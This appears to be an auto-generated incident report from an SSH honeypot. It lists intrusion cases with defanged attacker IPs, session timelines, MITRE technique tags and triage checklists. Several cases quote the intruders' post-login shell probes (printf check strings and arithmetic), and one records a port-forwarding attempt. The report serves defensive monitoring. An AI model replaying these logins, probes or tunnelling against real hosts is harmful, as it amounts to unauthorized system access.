| `2026-12-31 03:27:38` | `cowrie.login.success` |
| `2026-12-31 03:27:39` | `cowrie.client.size` |
| `2026-12-31 03:27:40` | `cowrie.session.params` |
| `2026-12-31 03:27:40` | `cowrie.command.input` |
| `2026-12-31 03:27:40` | `cowrie.command.input` |
| `2026-12-31 03:27:40` | `cowrie.command.input` |
| `2026-12-31 03:27:40` | `cowrie.command.input` |
| `2026-12-31 03:27:40` | `cowrie.command.input` |
| `2026-12-31 03:27:40` | `cowrie.command.input` |
| `2026-12-31 03:27:40` | `cowrie.command.input` |
| `2026-12-31 03:27:40` | `cowrie.command.input` |
| `2026-12-31 03:27:40` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]77` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]77` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-b6c207a86ba6

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]77` |
| **First Seen** | 2026-12-31 03:29 |
| **Last Seen** | 2026-12-31 03:29 |
| **Session Duration** | 6s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_d4790b4b237ba1fd4dcc6e015d613476_small_control'"'"' '"'"'check_d4790b4b237ba1fd4dcc6e015d613476'"'"'', printf '\n%s|%s\n' 'check_d4790b4b237ba1fd4dcc6e015d613476_small_control' 'check_d4790b4b237ba1fd4dcc6e015d613476', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_d4790b4b237ba1fd4dcc6e015d613476_small_math'"'"' "$((556*910+74))"', (556*910+74, printf '\n%s|%s\n' 'check_d4790b4b237ba1fd4dcc6e015d613476_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-31 03:29:03` | `cowrie.session.connect` |
| `2026-12-31 03:29:03` | `cowrie.client.version` |
| `2026-12-31 03:29:03` | `cowrie.client.kex` |
| `2026-12-31 03:29:05` | `cowrie.login.success` |
| `2026-12-31 03:29:07` | `cowrie.client.size` |
| `2026-12-31 03:29:07` | `cowrie.session.params` |
| `2026-12-31 03:29:08` | `cowrie.command.input` |
| `2026-12-31 03:29:08` | `cowrie.command.input` |
| `2026-12-31 03:29:08` | `cowrie.command.input` |
| `2026-12-31 03:29:08` | `cowrie.command.input` |
| `2026-12-31 03:29:08` | `cowrie.command.input` |
| `2026-12-31 03:29:08` | `cowrie.command.input` |
| `2026-12-31 03:29:08` | `cowrie.command.input` |
| `2026-12-31 03:29:08` | `cowrie.command.input` |
| `2026-12-31 03:29:08` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]77` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]77` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-dd617b0dabcf

| Field | Detail |
|---|---|
| **Source IP** | `103.20.122[.]54` |
| **First Seen** | 2026-12-31 03:30 |
| **Last Seen** | 2026-12-31 03:30 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-31 03:30:06` | `cowrie.session.connect` |
| `2026-12-31 03:30:06` | `cowrie.client.version` |
| `2026-12-31 03:30:06` | `cowrie.client.kex` |
| `2026-12-31 03:30:07` | `cowrie.login.success` |
| `2026-12-31 03:30:09` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `103.20.122[.]54` to AbuseIPDB if not already reported
- [ ] Block `103.20.122[.]54` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-9d03b897b4a6

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]77` |
| **First Seen** | 2026-12-31 03:30 |
| **Last Seen** | 2026-12-31 03:30 |
| **Session Duration** | 7s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_b28c040dae94efefd579ec417ae7f003_small_control'"'"' '"'"'check_b28c040dae94efefd579ec417ae7f003'"'"'', printf '\n%s|%s\n' 'check_b28c040dae94efefd579ec417ae7f003_small_control' 'check_b28c040dae94efefd579ec417ae7f003', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_b28c040dae94efefd579ec417ae7f003_small_math'"'"' "$((844*47+22))"', (844*47+22, printf '\n%s|%s\n' 'check_b28c040dae94efefd579ec417ae7f003_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-31 03:30:28` | `cowrie.session.connect` |
| `2026-12-31 03:30:29` | `cowrie.client.version` |
| `2026-12-31 03:30:29` | `cowrie.client.kex` |
| `2026-12-31 03:30:31` | `cowrie.login.success` |
| `2026-12-31 03:30:32` | `cowrie.client.size` |
| `2026-12-31 03:30:33` | `cowrie.session.params` |
| `2026-12-31 03:30:33` | `cowrie.command.input` |
| `2026-12-31 03:30:33` | `cowrie.command.input` |
| `2026-12-31 03:30:33` | `cowrie.command.input` |
| `2026-12-31 03:30:33` | `cowrie.command.input` |
| `2026-12-31 03:30:33` | `cowrie.command.input` |
| `2026-12-31 03:30:33` | `cowrie.command.input` |
| `2026-12-31 03:30:33` | `cowrie.command.input` |
| `2026-12-31 03:30:33` | `cowrie.command.input` |
| `2026-12-31 03:30:33` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]77` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]77` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-f43231cdae93

| Field | Detail |
|---|---|
| **Source IP** | `134.195.138[.]107` |
| **First Seen** | 2026-12-31 03:30 |
| **Last Seen** | 2026-12-31 03:31 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-31 03:30:59` | `cowrie.session.connect` |
| `2026-12-31 03:30:59` | `cowrie.client.version` |
| `2026-12-31 03:31:00` | `cowrie.client.kex` |
| `2026-12-31 03:31:01` | `cowrie.login.success` |
| `2026-12-31 03:31:03` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `134.195.138[.]107` to AbuseIPDB if not already reported
- [ ] Block `134.195.138[.]107` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-81939816f55a

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]77` |
| **First Seen** | 2026-12-31 03:31 |
| **Last Seen** | 2026-12-31 03:32 |
| **Session Duration** | 8s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_3803072d1dbd85cc98fc6da438a885ee_small_control'"'"' '"'"'check_3803072d1dbd85cc98fc6da438a885ee'"'"'', printf '\n%s|%s\n' 'check_3803072d1dbd85cc98fc6da438a885ee_small_control' 'check_3803072d1dbd85cc98fc6da438a885ee', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_3803072d1dbd85cc98fc6da438a885ee_small_math'"'"' "$((382*847+81))"', (382*847+81, printf '\n%s|%s\n' 'check_3803072d1dbd85cc98fc6da438a885ee_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-31 03:31:57` | `cowrie.session.connect` |
| `2026-12-31 03:31:57` | `cowrie.client.version` |
| `2026-12-31 03:31:57` | `cowrie.client.kex` |
| `2026-12-31 03:31:59` | `cowrie.login.success` |
| `2026-12-31 03:32:01` | `cowrie.client.size` |
| `2026-12-31 03:32:02` | `cowrie.session.params` |
| `2026-12-31 03:32:02` | `cowrie.command.input` |
| `2026-12-31 03:32:02` | `cowrie.command.input` |
| `2026-12-31 03:32:02` | `cowrie.command.input` |
| `2026-12-31 03:32:02` | `cowrie.command.input` |
| `2026-12-31 03:32:02` | `cowrie.command.input` |
| `2026-12-31 03:32:02` | `cowrie.command.input` |
| `2026-12-31 03:32:02` | `cowrie.command.input` |
| `2026-12-31 03:32:02` | `cowrie.command.input` |
| `2026-12-31 03:32:02` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]77` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]77` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-4b9fce8f236f

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]77` |
| **First Seen** | 2026-12-31 03:33 |
| **Last Seen** | 2026-12-31 03:33 |
| **Session Duration** | 6s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_b9d6448fdbd1879a2483c0c93fc3a485_small_control'"'"' '"'"'check_b9d6448fdbd1879a2483c0c93fc3a485'"'"'', printf '\n%s|%s\n' 'check_b9d6448fdbd1879a2483c0c93fc3a485_small_control' 'check_b9d6448fdbd1879a2483c0c93fc3a485', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_b9d6448fdbd1879a2483c0c93fc3a485_small_math'"'"' "$((716*705+45))"', (716*705+45, printf '\n%s|%s\n' 'check_b9d6448fdbd1879a2483c0c93fc3a485_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-31 03:33:26` | `cowrie.session.connect` |
| `2026-12-31 03:33:26` | `cowrie.client.version` |
| `2026-12-31 03:33:26` | `cowrie.client.kex` |
| `2026-12-31 03:33:28` | `cowrie.login.success` |
| `2026-12-31 03:33:29` | `cowrie.client.size` |
| `2026-12-31 03:33:30` | `cowrie.session.params` |
| `2026-12-31 03:33:30` | `cowrie.command.input` |
| `2026-12-31 03:33:30` | `cowrie.command.input` |
| `2026-12-31 03:33:30` | `cowrie.command.input` |
| `2026-12-31 03:33:30` | `cowrie.command.input` |
| `2026-12-31 03:33:30` | `cowrie.command.input` |
| `2026-12-31 03:33:30` | `cowrie.command.input` |
| `2026-12-31 03:33:30` | `cowrie.command.input` |
| `2026-12-31 03:33:30` | `cowrie.command.input` |
| `2026-12-31 03:33:30` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]77` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]77` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-9ba4546c54e0

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]77` |
| **First Seen** | 2026-12-31 03:34 |
| **Last Seen** | 2026-12-31 03:35 |
| **Session Duration** | 8s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_e4324a5f48cba0497ddcb0ced9aee89b_small_control'"'"' '"'"'check_e4324a5f48cba0497ddcb0ced9aee89b'"'"'', printf '\n%s|%s\n' 'check_e4324a5f48cba0497ddcb0ced9aee89b_small_control' 'check_e4324a5f48cba0497ddcb0ced9aee89b', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_e4324a5f48cba0497ddcb0ced9aee89b_small_math'"'"' "$((593*211+25))"', (593*211+25, printf '\n%s|%s\n' 'check_e4324a5f48cba0497ddcb0ced9aee89b_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-31 03:34:55` | `cowrie.session.connect` |
| `2026-12-31 03:34:55` | `cowrie.client.version` |
| `2026-12-31 03:34:55` | `cowrie.client.kex` |
| `2026-12-31 03:34:58` | `cowrie.login.success` |
| `2026-12-31 03:34:59` | `cowrie.client.size` |
| `2026-12-31 03:35:00` | `cowrie.session.params` |
| `2026-12-31 03:35:01` | `cowrie.command.input` |
| `2026-12-31 03:35:01` | `cowrie.command.input` |
| `2026-12-31 03:35:01` | `cowrie.command.input` |
| `2026-12-31 03:35:01` | `cowrie.command.input` |
| `2026-12-31 03:35:01` | `cowrie.command.input` |
| `2026-12-31 03:35:01` | `cowrie.command.input` |
| `2026-12-31 03:35:01` | `cowrie.command.input` |
| `2026-12-31 03:35:01` | `cowrie.command.input` |
| `2026-12-31 03:35:01` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]77` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]77` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-2a2ce48431c4

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]77` |
| **First Seen** | 2026-12-31 03:36 |
| **Last Seen** | 2026-12-31 03:36 |
| **Session Duration** | 7s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_7f9752f394e3e9c7fcaaab926fc85e1c_small_control'"'"' '"'"'check_7f9752f394e3e9c7fcaaab926fc85e1c'"'"'', printf '\n%s|%s\n' 'check_7f9752f394e3e9c7fcaaab926fc85e1c_small_control' 'check_7f9752f394e3e9c7fcaaab926fc85e1c', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_7f9752f394e3e9c7fcaaab926fc85e1c_small_math'"'"' "$((760*425+72))"', (760*425+72, printf '\n%s|%s\n' 'check_7f9752f394e3e9c7fcaaab926fc85e1c_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-31 03:36:24` | `cowrie.session.connect` |
| `2026-12-31 03:36:24` | `cowrie.client.version` |
| `2026-12-31 03:36:24` | `cowrie.client.kex` |
| `2026-12-31 03:36:26` | `cowrie.login.success` |
| `2026-12-31 03:36:28` | `cowrie.client.size` |
| `2026-12-31 03:36:28` | `cowrie.session.params` |
| `2026-12-31 03:36:29` | `cowrie.command.input` |
| `2026-12-31 03:36:29` | `cowrie.command.input` |
| `2026-12-31 03:36:29` | `cowrie.command.input` |
| `2026-12-31 03:36:29` | `cowrie.command.input` |
| `2026-12-31 03:36:29` | `cowrie.command.input` |
| `2026-12-31 03:36:29` | `cowrie.command.input` |
| `2026-12-31 03:36:29` | `cowrie.command.input` |
| `2026-12-31 03:36:29` | `cowrie.command.input` |
| `2026-12-31 03:36:29` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]77` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]77` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-589cbc08e685

| Field | Detail |
|---|---|
| **Source IP** | `64.227.120[.]102` |
| **First Seen** | 2026-12-31 03:37 |
| **Last Seen** | 2026-12-31 03:37 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-31 03:37:28` | `cowrie.session.connect` |
| `2026-12-31 03:37:28` | `cowrie.client.version` |
| `2026-12-31 03:37:28` | `cowrie.client.kex` |
| `2026-12-31 03:37:29` | `cowrie.login.success` |
| `2026-12-31 03:37:30` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `64.227.120[.]102` to AbuseIPDB if not already reported
- [ ] Block `64.227.120[.]102` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-8982e02fb061

| Field | Detail |
|---|---|
| **Source IP** | `94.125.103[.]132` |
| **First Seen** | 2026-12-31 03:37 |
| **Last Seen** | 2026-12-31 03:37 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-31 03:37:35` | `cowrie.session.connect` |
| `2026-12-31 03:37:35` | `cowrie.client.version` |
| `2026-12-31 03:37:35` | `cowrie.client.kex` |
| `2026-12-31 03:37:36` | `cowrie.login.success` |
| `2026-12-31 03:37:36` | `cowrie.direct-tcpip.request` |
| `2026-12-31 03:37:36` | `cowrie.direct-tcpip.ja4h` |
| `2026-12-31 03:37:36` | `cowrie.direct-tcpip.data` |
| `2026-12-31 03:37:36` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `94.125.103[.]132` to AbuseIPDB if not already reported
- [ ] Block `94.125.103[.]132` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-17f444ae5058

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]77` |
| **First Seen** | 2026-12-31 03:37 |
| **Last Seen** | 2026-12-31 03:37 |
| **Session Duration** | 6s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_e57b7017972d4aec28be38f72891b196_small_control'"'"' '"'"'check_e57b7017972d4aec28be38f72891b196'"'"'', printf '\n%s|%s\n' 'check_e57b7017972d4aec28be38f72891b196_small_control' 'check_e57b7017972d4aec28be38f72891b196', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_e57b7017972d4aec28be38f72891b196_small_math'"'"' "$((922*948+63))"', (922*948+63, printf '\n%s|%s\n' 'check_e57b7017972d4aec28be38f72891b196_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-31 03:37:51` | `cowrie.session.connect` |
| `2026-12-31 03:37:51` | `cowrie.client.version` |
| `2026-12-31 03:37:51` | `cowrie.client.kex` |
| `2026-12-31 03:37:53` | `cowrie.login.success` |
| `2026-12-31 03:37:55` | `cowrie.client.size` |
| `2026-12-31 03:37:55` | `cowrie.session.params` |
| `2026-12-31 03:37:56` | `cowrie.command.input` |
| `2026-12-31 03:37:56` | `cowrie.command.input` |
| `2026-12-31 03:37:56` | `cowrie.command.input` |
| `2026-12-31 03:37:56` | `cowrie.command.input` |
| `2026-12-31 03:37:56` | `cowrie.command.input` |
| `2026-12-31 03:37:56` | `cowrie.command.input` |
| `2026-12-31 03:37:56` | `cowrie.command.input` |
| `2026-12-31 03:37:56` | `cowrie.command.input` |
| `2026-12-31 03:37:56` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]77` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]77` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### Additional priority cases (307) — compact view

| Case | Severity | Source IP | First Seen | Auth | Cmds | DL | TTPs |
|---|---|---|---|---|---|---|---|
| IR-be93fbad535d | HIGH | `92.118.39[.]77` | 2026-12-31 03:39 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-2c5e5eed2b09 | HIGH | `8.210.104[.]151` | 2026-12-31 03:39 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-c6beb62d2b22 | HIGH | `8.210.104[.]151` | 2026-12-31 03:39 | Y | 0 | 0 | `T1078 · T1592` |
| IR-a91b1249efa5 | HIGH | `210.79.142[.]87` | 2026-12-31 03:41 | Y | 0 | 0 | `T1078 · T1592` |
| IR-490c6cfc1adb | HIGH | `92.118.39[.]77` | 2026-12-31 03:42 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-3991338a06cf | HIGH | `92.118.39[.]77` | 2026-12-31 03:43 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-df6adc3ac90f | HIGH | `92.118.39[.]77` | 2026-12-31 03:44 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-2cd3a096426f | HIGH | `92.118.39[.]77` | 2026-12-31 03:46 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-ddf084eb0969 | HIGH | `41.185.26[.]240` | 2026-12-31 03:47 | Y | 0 | 0 | `T1078 · T1592` |
| IR-edbb13224708 | HIGH | `92.118.39[.]77` | 2026-12-31 03:47 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-14d5e630359d | HIGH | `92.118.39[.]77` | 2026-12-31 03:49 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-ed68d62424fd | HIGH | `47.85.92[.]45` | 2026-12-31 03:50 | Y | 0 | 0 | `T1078 · T1592` |
| IR-1a497c224597 | HIGH | `92.118.39[.]77` | 2026-12-31 03:50 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-52cfbdbad831 | HIGH | `35.210.93[.]174` | 2026-12-31 03:51 | Y | 0 | 0 | `T1078 · T1592` |
| IR-0fd99f9309a0 | HIGH | `92.118.39[.]77` | 2026-12-31 03:52 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-537aac787845 | HIGH | `47.79.240[.]23` | 2026-12-31 03:52 | Y | 0 | 0 | `T1078 · T1592` |
| IR-63941ffb1685 | HIGH | `92.118.39[.]77` | 2026-12-31 03:53 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-5596e690f4e7 | HIGH | `92.118.39[.]77` | 2026-12-31 03:54 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-ae0911694778 | HIGH | `92.118.39[.]77` | 2026-12-31 03:56 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-aa46c20044f8 | HIGH | `92.118.39[.]77` | 2026-12-31 03:57 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-1e85c58dbd6e | HIGH | `92.118.39[.]77` | 2026-12-31 03:59 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-77831094d8c2 | HIGH | `107.155.15[.]218` | 2026-12-31 04:00 | Y | 0 | 0 | `T1078 · T1592` |
| IR-247ea439ab81 | HIGH | `92.118.39[.]77` | 2026-12-31 04:00 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-c0e771a1447e | HIGH | `92.118.39[.]77` | 2026-12-31 04:01 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-f065b8603330 | HIGH | `68.183.92[.]87` | 2026-12-31 04:02 | Y | 0 | 0 | `T1078 · T1592` |
| IR-b8651d726cb7 | HIGH | `92.118.39[.]77` | 2026-12-31 04:03 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-eb232839697c | HIGH | `1.15.179[.]199` | 2026-12-31 04:03 | Y | 0 | 0 | `T1078 · T1592` |
| IR-82f986b982b7 | HIGH | `92.118.39[.]77` | 2026-12-31 04:04 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-513972afbdd1 | HIGH | `92.118.39[.]77` | 2026-12-31 04:05 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-c9057e7aee9b | HIGH | `129.121.145[.]187` | 2026-12-31 04:06 | Y | 0 | 0 | `T1078 · T1592` |
| IR-1d8ab7f39831 | HIGH | `92.118.39[.]77` | 2026-12-31 04:07 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-726d388222c9 | HIGH | `8.222.188[.]216` | 2026-12-31 04:08 | Y | 0 | 0 | `T1078 · T1592` |
| IR-d6938f328158 | HIGH | `92.118.39[.]77` | 2026-12-31 04:08 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d9c59b36e194 | HIGH | `92.118.39[.]77` | 2026-12-31 04:09 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-902c7c324474 | HIGH | `92.118.39[.]77` | 2026-12-31 04:11 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-cfb06209801f | HIGH | `39.104.82[.]170` | 2026-12-31 04:11 | Y | 0 | 0 | `T1078 · T1592` |
| IR-cab33fe868a9 | HIGH | `92.118.39[.]77` | 2026-12-31 04:12 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-32028db5cfa6 | HIGH | `92.118.39[.]77` | 2026-12-31 04:13 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-50a9c14090db | HIGH | `47.237.125[.]170` | 2026-12-31 04:14 | Y | 0 | 0 | `T1078 · T1592` |
| IR-a0f7f8149299 | HIGH | `92.118.39[.]77` | 2026-12-31 04:15 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-8708d7c8d1a9 | HIGH | `143.110.187[.]22` | 2026-12-31 04:16 | Y | 0 | 0 | `T1078 · T1592` |
| IR-a03a0b303d20 | HIGH | `92.118.39[.]77` | 2026-12-31 04:16 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-4a4978c203dc | HIGH | `203.192.232[.]180` | 2026-12-31 04:16 | Y | 0 | 0 | `T1078 · T1592` |
| IR-b3897f30e543 | HIGH | `92.118.39[.]77` | 2026-12-31 04:17 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-1ef0b573f4cb | HIGH | `91.92.199[.]36` | 2026-12-31 04:17 | Y | 0 | 0 | `T1078 · T1592` |
| IR-3786b339543d | HIGH | `92.118.39[.]77` | 2026-12-31 04:18 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-351bdb6615c4 | HIGH | `92.118.39[.]77` | 2026-12-31 04:20 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-a1fdf01264d7 | HIGH | `92.118.39[.]77` | 2026-12-31 04:21 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-7ec328a371dd | HIGH | `77.239.124[.]242` | 2026-12-31 04:21 | Y | 1 | 0 | `T1078 · T1592` |
| IR-fdb6c7bedf54 | HIGH | `92.118.39[.]77` | 2026-12-31 04:22 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-927323cb6e6a | HIGH | `92.118.39[.]77` | 2026-12-31 04:24 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-3b2a03f7dc58 | HIGH | `92.118.39[.]77` | 2026-12-31 04:25 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-1b01d8698038 | HIGH | `92.118.39[.]77` | 2026-12-31 04:26 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-dd2bcc207fb7 | HIGH | `92.118.39[.]77` | 2026-12-31 04:28 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-138c51dc6990 | HIGH | `92.118.39[.]77` | 2026-12-31 04:29 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-07450a46e29b | HIGH | `14.55.144[.]22` | 2026-12-31 04:31 | Y | 0 | 0 | `T1078 · T1592` |
| IR-5efec13121ec | HIGH | `92.118.39[.]10` | 2026-12-31 04:32 | Y | 0 | 0 | `T1078` |
| IR-23fca312fcec | HIGH | `200.70.56[.]202` | 2026-12-31 04:32 | Y | 0 | 0 | `T1078 · T1592` |
| IR-ed55667dac05 | HIGH | `179.176.210[.]17` | 2026-12-31 04:36 | Y | 0 | 0 | `T1078 · T1592` |
| IR-e100951eefcf | HIGH | `114.130.85[.]36` | 2026-12-31 04:36 | Y | 0 | 0 | `T1078 · T1592` |
| IR-c03c7ac57cba | HIGH | `47.84.46[.]102` | 2026-12-31 04:50 | Y | 0 | 0 | `T1078 · T1592` |
| IR-d47a5fbc41e3 | HIGH | `137.184.76[.]77` | 2026-12-31 04:55 | Y | 0 | 0 | `T1078 · T1592` |
| IR-fed24b976843 | HIGH | `47.254.28[.]144` | 2026-12-31 04:57 | Y | 0 | 0 | `T1078 · T1592` |
| IR-ef66bf59f3c4 | HIGH | `8.222.139[.]26` | 2026-12-31 05:01 | Y | 0 | 0 | `T1078 · T1592` |
| IR-032a4cca6cf8 | HIGH | `8.138.33[.]162` | 2026-12-31 05:02 | Y | 0 | 0 | `T1078 · T1592` |
| IR-500ba62ee9d2 | HIGH | `121.43.54[.]200` | 2026-12-31 05:03 | Y | 0 | 0 | `T1078 · T1592` |
| IR-6c113250c9c1 | HIGH | `8.219.254[.]90` | 2026-12-31 05:08 | Y | 0 | 0 | `T1078 · T1592` |
